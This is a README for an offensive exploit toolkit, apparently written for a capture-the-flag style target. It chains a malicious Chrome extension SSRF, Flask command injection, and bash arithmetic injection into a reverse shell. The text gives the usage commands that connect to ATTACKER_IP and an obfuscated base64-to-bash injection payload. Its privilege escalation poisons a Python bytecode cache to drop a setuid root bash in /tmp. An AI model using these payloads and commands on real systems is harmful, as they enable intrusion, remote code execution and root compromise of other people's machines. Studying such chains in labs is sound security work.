# Multi-Stage Web Exploitation Toolkit

Attack chain: **Chrome Extension SSRF → Flask RCE → Bash Injection → Python Bytecode Poisoning**

## Attack Flow

1. **Chrome Extension SSRF**: Malicious service worker with `<all_urls>` permissions bypasses SOP
2. **Flask RCE**: `subprocess.run(["./routines.sh", user_input])` without sanitization  
3. **Bash Injection**: Arithmetic evaluation `[[ "$1" -eq ... ]]` executes `$()` command substitution
4. **Privesc**: Python `__pycache__` poisoning via writable cache directory

## Foothold Exploitation

```bash
# Generate malicious extension
python3 exploit.py --lhost 10.10.15.XX --lport 5000

# Auto-upload + listener
python3 exploit.py --lhost ATTACKER_IP --lport 5000 --target http://TARGET --upload --listener

# With proxy debugging
python3 exploit.py --lhost ATTACKER_IP --lport 5000 --proxy --listener
```

**Manual Steps:**
1. Upload generated `extension.zip` to target
2. Browser auto-triggers exploit on page load
3. Reverse shell connects to port 5001 (lport+1)

## Privilege Escalation

```bash
# After gaining user shell
python3 privesc/privesc.py
sudo /opt/extensiontool/extension_tool.py --ext Timer
/tmp/rootbash -p
```

## Payloads

**Bash injection vector:**
```bash
a[$(echo 'BASE64_COMMAND'|base64 -d|bash)]
```

**Python bytecode poisoning:**
- Overwrites `/opt/extensiontool/__pycache__/extension_utils.cpython-312.pyc`  
- Payload: `cp /usr/bin/bash /tmp/rootbash && chmod +s /tmp/rootbash`

## Project Structure

```
├── exploit.py          # Main framework (400 lines)
├── fodac/             # Extension source files  
├── test/              # Vulnerable test app
└── privesc/           # Bytecode poisoning exploit
```

